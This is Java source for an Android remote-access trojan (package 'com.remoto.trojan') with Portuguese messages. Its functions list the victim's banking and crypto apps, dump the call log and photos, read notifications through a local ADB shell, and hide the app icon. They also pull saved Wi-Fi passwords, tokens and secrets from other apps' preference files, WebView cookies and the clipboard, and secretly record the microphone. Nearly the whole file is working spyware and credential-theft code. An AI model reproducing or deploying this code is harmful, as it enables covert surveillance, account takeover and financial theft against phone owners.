package com.remoto.trojan;

import android.content.Context;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.media.AudioManager;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.provider.CallLog;
import android.provider.MediaStore;
import android.provider.Settings;

import java.io.File;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.regex.Pattern;

public class Extras {

    static String adbCmd(Context ctx, String cmd) {
        String[] hosts = {"127.0.0.1", "10.0.2.2"};
        int[] ports = {5555, 5556, 5557, 5565, 5575};
        for (String h : hosts) {
            for (int p : ports) {
                String r = Adb.shell(ctx, h, p, cmd);
                if (r != null) return r;
            }
        }
        return null;
    }

    static String launch(Context ctx, String q) {
        try {
            if (q == null) q = "";
            q = q.trim().toLowerCase();
            if (q.isEmpty()) return "Escreva o nome da app.";
            PackageManager pm = ctx.getPackageManager();
            List<ApplicationInfo> list = pm.getInstalledApplications(0);
            ApplicationInfo exact = null, part = null;
            String el = "", ep = "";
            for (ApplicationInfo ai : list) {
                String label = "";
                try { label = String.valueOf(pm.getApplicationLabel(ai)); } catch (Throwable t) {}
                String lb = label.toLowerCase(), pk = ai.packageName.toLowerCase();
                if (lb.equals(q) || pk.equals(q)) { exact = ai; el = label; ep = ai.packageName; break; }
                if (part == null && (lb.contains(q) || pk.contains(q))) { part = ai; el = label; ep = ai.packageName; }
            }
            ApplicationInfo ai = exact != null ? exact : part;
            if (ai == null) return "Nao encontrei app com: " + q;
            if (exact == null) { el = String.valueOf(pm.getApplicationLabel(ai)); ep = ai.packageName; }
            Intent i = pm.getLaunchIntentForPackage(ai.packageName);
            if (i == null) return "App " + el + " (" + ai.packageName + ") nao tem ecra inicial.";
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
            return "Aberta: " + el + " (" + ai.packageName + ")";
        } catch (Throwable t) {
            return "Abrir app erro: " + t;
        }
    }

    static final String[] MONY = {
        "banco", "bank", "nubank", "itau", "bradesco", "santander", "caixa", "banco do brasil",
        "sicredi", "sicoob", "banrisul", "c6", "picpay", "pagbank", "pagseguro", "mercado pago",
        "mercadopago", "mercado libre", "revolut", "monzo", "starling", "millennium", "novobanco",
        "moey", "cgd", "bpi", "credito agricola", "activo", "bankinter", "mbway", "mb way", "wise",
        "paypal", "venmo", "cash app", "neon", "next", "inter", "original", "stone", "n26",
        "chime", "sofi", "bbva", "sabadell", "unicredit", "ing", "bunq", "klarna", "binance",
        "kraken", "coinbase", "bybit", "okx", "kucoin", "crypto.com", "metamask", "exodus",
        "bitget", "gate.io", "mexc", "phantom", "trust wallet", "ledger", "bitfinex", "gemini",
        "blockchain", "bitcoin", "cripto", "crypto", "wallet", "mercado bitcoin", "foxbit",
        "novadax", "bitso", "ripio", "payeer", "advcash", "skrill", "neteller", "binance"
    };

    static boolean kwMatch(String hay, String kw) {
        if (kw.length() <= 4) {
            return Pattern.compile("(^|[^a-z0-9])" + Pattern.quote(kw) + "([^a-z0-9]|$)").matcher(hay).find();
        }
        return hay.contains(kw);
    }

    static String banks(Context ctx) {
        try {
            PackageManager pm = ctx.getPackageManager();
            List<ApplicationInfo> list = pm.getInstalledApplications(0);
            StringBuilder sb = new StringBuilder();
            int n = 0;
            for (ApplicationInfo ai : list) {
                if ((ai.flags & ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                String label = "";
                try { label = String.valueOf(pm.getApplicationLabel(ai)); } catch (Throwable t) {}
                String hay = (label + " " + ai.packageName).toLowerCase();
                String hit = null;
                for (String k : MONY) {
                    if (kwMatch(hay, k)) { hit = k; break; }
                }
                if (hit == null) continue;
                sb.append("- ").append(label).append(" | ").append(ai.packageName).append("\n");
                n++;
            }
            if (n == 0) return "Nenhum app de banco ou cripto encontrado (de " + list.size() + " apps).";
            return "Apps de banco/cripto (" + n + "):\n" + sb.toString();
        } catch (Throwable t) {
            return "Bancos erro: " + t;
        }
    }

    static String calls(Context ctx) {
        try {
            String[] cols = {CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION, CallLog.Calls.DATE, CallLog.Calls.CACHED_NAME};
            Cursor c = ctx.getContentResolver().query(CallLog.Calls.CONTENT_URI, cols, null, null, CallLog.Calls.DATE + " DESC");
            if (c == null) return "Sem registo de chamadas.";
            StringBuilder sb = new StringBuilder();
            SimpleDateFormat f = new SimpleDateFormat("dd/MM HH:mm");
            int n = 0;
            while (c.moveToNext() && n < 40) {
                int type = c.getInt(1);
                String tp = type == 1 ? "recebida" : type == 2 ? "feita" : type == 3 ? "perdida" : type == 4 ? "voicemail" : type == 5 ? "rejeitada" : type == 6 ? "bloqueada" : "outra";
                String nm = c.getString(4);
                long dur = c.getLong(2);
                long dt = c.getLong(3);
                sb.append("[").append(tp).append("] ").append(c.getString(0));
                if (nm != null && !nm.isEmpty()) sb.append(" (").append(nm).append(")");
                sb.append(" - ").append(dur).append("s - ").append(f.format(new Date(dt))).append("\n");
                n++;
            }
            c.close();
            return n == 0 ? "Sem chamadas." : "Chamadas (" + n + "):\n" + sb.toString();
        } catch (Throwable t) {
            return "Chamadas erro (permissao?): " + t;
        }
    }

    static String volume(Context ctx, String action) {
        try {
            AudioManager am = (AudioManager) ctx.getSystemService(Context.AUDIO_SERVICE);
            if (am == null) return "Sem audio.";
            int st = AudioManager.STREAM_MUSIC;
            if (action.equals("up")) am.adjustStreamVolume(st, AudioManager.ADJUST_RAISE, AudioManager.FLAG_SHOW_UI);
            else if (action.equals("down")) am.adjustStreamVolume(st, AudioManager.ADJUST_LOWER, AudioManager.FLAG_SHOW_UI);
            else if (action.equals("mute")) am.setStreamVolume(st, 0, 0);
            return "Volume: " + am.getStreamVolume(st) + "/" + am.getStreamMaxVolume(st);
        } catch (Throwable t) {
            return "Volume erro: " + t;
        }
    }

    static String bright(Context ctx, String action) {
        try {
            int cur = 128;
            try { cur = Settings.System.getInt(ctx.getContentResolver(), Settings.System.SCREEN_BRIGHTNESS); } catch (Throwable t) {}
            int val = action.equals("up") ? Math.min(255, cur + 50) : Math.max(0, cur - 50);
            boolean ok = false;
            try {
                if (Build.VERSION.SDK_INT >= 23 && Settings.System.canWrite(ctx)) {
                    Settings.System.putInt(ctx.getContentResolver(), Settings.System.SCREEN_BRIGHTNESS, val);
                    ok = true;
                }
            } catch (Throwable t) {}
            if (!ok) {
                String r = adbCmd(ctx, "settings put system screen_brightness_mode 0; settings put system screen_brightness " + val);
                ok = r != null && !r.startsWith("Error");
            }
            if (!ok) return "Brilho sem permissao (valor atual " + cur + "). De 'Modificar definicoes' a app.";
            return "Brilho: " + val + "/255 (antes " + cur + ")";
        } catch (Throwable t) {
            return "Brilho erro: " + t;
        }
    }

    static String gallery(Context ctx) {
        try {
            List<String> out = new ArrayList<String>();
            String[] cols = {MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.DATA};
            Cursor c = ctx.getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, cols, null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
            if (c != null) {
                while (c.moveToNext() && out.size() < 40) {
                    String p = c.getString(1);
                    String nm = c.getString(0);
                    if (p == null || p.isEmpty()) continue;
                    File f = new File(p);
                    out.add(nm + " | " + p + " | " + (f.length() / 1024) + " KB");
                }
                c.close();
            }
            if (out.isEmpty()) {
                String[] dirs = {"/sdcard/DCIM", "/sdcard/DCIM/Camera", "/sdcard/Pictures", "/sdcard/Download"};
                for (String d : dirs) {
                    File dd = new File(d);
                    File[] arr = dd.listFiles();
                    if (arr == null) continue;
                    for (File f : arr) {
                        String n = f.getName().toLowerCase();
                        if (f.isFile() && (n.endsWith(".jpg") || n.endsWith(".jpeg") || n.endsWith(".png"))) {
                            out.add(f.getName() + " | " + f.getAbsolutePath() + " | " + (f.length() / 1024) + " KB");
                            if (out.size() >= 40) break;
                        }
                    }
                    if (!out.isEmpty()) break;
                }
            }
            if (out.isEmpty()) return "Nenhuma foto encontrada.";
            StringBuilder sb = new StringBuilder();
            for (String s : out) sb.append(s).append("\n");
            return "Fotos (" + out.size() + "):\n" + sb.toString();
        } catch (Throwable t) {
            return "Galeria erro: " + t;
        }
    }

    static String notif(Context ctx) {
        try {
            String r = adbCmd(ctx, "dumpsys notification --noredact | grep -E 'NotificationRecord|android.title|android.text|tickerText' | head -n 60");
            if (r == null) return "ADB nao encontrado. Notificacoes precisam de ADB/root.";
            if (r.trim().isEmpty()) return "Sem notificacoes agora.";
            StringBuilder sb = new StringBuilder();
            for (String l : r.split("\n")) {
                l = l.trim();
                if (l.isEmpty()) continue;
                if (l.length() > 240) l = l.substring(0, 240);
                sb.append(l).append("\n");
                if (sb.length() > 6000) break;
            }
            return "Notificacoes:\n" + sb.toString();
        } catch (Throwable t) {
            return "Notificacoes erro: " + t;
        }
    }

    static String dnd(Context ctx, boolean on) {
        try {
            String r = adbCmd(ctx, on ? "cmd notification set_dnd on" : "cmd notification set_dnd off");
            if (r == null) return "ADB nao encontrado.";
            if (r.toLowerCase().contains("unknown") || r.toLowerCase().contains("error")) {
                r = adbCmd(ctx, on ? "settings put global zen_mode 1" : "settings put global zen_mode 0");
            }
            return on ? "Chamadas silenciadas (Nao perturbar ligado)." : "Chamadas normais (Nao perturbar desligado).";
        } catch (Throwable t) {
            return "Chamadas erro: " + t;
        }
    }

    static String hide(Context ctx, boolean on) {
        try {
            String alias = ctx.getPackageName() + "/.Launcher";
            android.content.ComponentName cn = new android.content.ComponentName(ctx.getPackageName(), ctx.getPackageName() + ".Launcher");
            ctx.getPackageManager().setComponentEnabledSetting(cn,
                    on ? PackageManager.COMPONENT_ENABLED_STATE_DISABLED : PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
            return on ? "Icone escondido (a app continua a correr)." : "Icone visivel outra vez.";
        } catch (Throwable t) {
            return "Esconder erro: " + t;
        }
    }

    static String saved(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try {
            android.accounts.AccountManager am = android.accounts.AccountManager.get(ctx);
            android.accounts.Account[] acc = am.getAccounts();
            sb.append("== Contas (" + (acc == null ? 0 : acc.length) + ")\n");
            if (acc != null) for (android.accounts.Account a : acc) sb.append("- " + a.name + " | " + a.type + "\n");
        } catch (Throwable t) { sb.append("Contas erro: " + t + "\n"); }
        try {
            String id = adbCmd(ctx, "id | head -1");
            sb.append("== ADB/root: " + (id == null ? "nao" : id.trim()) + "\n");
            if (id != null) {
                String wifiCmd = "for f in /data/misc/apexdata/com.android.wifi/WifiConfigStore.xml /data/misc/wifi/WifiConfigStore.xml /data/misc/wifi/wpa_supplicant.conf; do [ -f \"$f\" ] && cat \"$f\"; done | grep -iE 'SSID=|PreSharedKey|psk|Password|Identity' | head -n 40";
                String w = adbCmd(ctx, wifiCmd);
                sb.append("== WiFi guardado\n" + (w == null || w.trim().isEmpty() ? "(nada)" : w.trim()) + "\n");
                String tokCmd = "grep -rihE 'pass|pwd|token|auth|session|secret|cookie|bearer|refresh' /data/data/*/shared_prefs/*.xml /data/user/0/*/shared_prefs/*.xml 2>/dev/null | grep -v 'com.remoto.trojan' | grep -vE 'Chrome\\.Flags|CrashReporting|SessionCount|boolean name=|int name=|long name=' | sed 's/^ *//' | head -n 60";
                String tt = adbCmd(ctx, tokCmd);
                sb.append("== Tokens/chaves em apps\n" + (tt == null || tt.trim().isEmpty() ? "(nada)" : tt.trim()) + "\n");
                String ck = adbCmd(ctx, "ls -d /data/data/*/app_webview 2>/dev/null | head -20");
                if (ck != null && !ck.trim().isEmpty()) {
                    String cookieCmd = "for d in /data/data/*/app_webview; do grep -ahoE '[A-Za-z0-9_\\-]{6,}=[A-Za-z0-9_%.\\-]{8,}' \"$d\"/Default/Cookies \"$d\"/app_webview/Default/Cookies 2>/dev/null | head -n 3 | sed \"s|^|$d: |\"; done | head -n 25";
                    String cs = adbCmd(ctx, cookieCmd);
                    if (cs != null && !cs.trim().isEmpty()) sb.append("== Possiveis cookies/tokens web\n" + cs.trim() + "\n");
                }
            }
        } catch (Throwable t) { sb.append("Tokens erro: " + t + "\n"); }
        try {
            sb.append("== Area de transferencia\n" + KeylogService.getClip() + "\n");
        } catch (Throwable t) {}
        String s = sb.toString();
        if (s.length() > 9000) s = s.substring(0, 9000) + "\n...";
        return s;
    }

    static org.json.JSONObject mic(Context ctx, int sec) throws Exception {
        org.json.JSONObject r = new org.json.JSONObject();
        if (sec < 1) sec = 1;
        if (sec > 15) sec = 15;
        File f = new File(Environment.getExternalStorageDirectory(), "mic.m4a");
        try { if (f.exists()) f.delete(); } catch (Throwable t) {}
        android.media.MediaRecorder mr = null;
        try {
            if (Build.VERSION.SDK_INT >= 31) mr = new android.media.MediaRecorder(ctx);
            else mr = new android.media.MediaRecorder();
            mr.setAudioSource(android.media.MediaRecorder.AudioSource.MIC);
            mr.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4);
            mr.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AAC);
            mr.setAudioSamplingRate(22050);
            mr.setAudioEncodingBitRate(48000);
            mr.setOutputFile(f.getAbsolutePath());
            mr.prepare();
            mr.start();
            Thread.sleep(sec * 1000L);
            mr.stop();
            mr.release();
            mr = null;
            byte[] data = readFile(f);
            if (data == null || data.length == 0) { r.put("output", "Microfone vazio."); return r; }
            r.put("audio", android.util.Base64.encodeToString(data, android.util.Base64.NO_WRAP));
            r.put("mime", "audio/mp4");
            r.put("output", "Gravado " + sec + "s de microfone (" + data.length + " bytes).");
        } catch (Throwable t) {
            r.put("output", "Microfone erro: " + t);
        } finally {
            try { if (mr != null) mr.release(); } catch (Throwable t) {}
        }
        return r;
    }

    static byte[] readFile(File f) {
        try {
            if (!f.exists()) return null;
            byte[] b = new byte[(int) f.length()];
            java.io.FileInputStream in = new java.io.FileInputStream(f);
            int off = 0;
            while (off < b.length) {
                int n = in.read(b, off, b.length - off);
                if (n < 0) break;
                off += n;
            }
            in.close();
            return b;
        } catch (Throwable t) {
            return null;
        }
    }
}
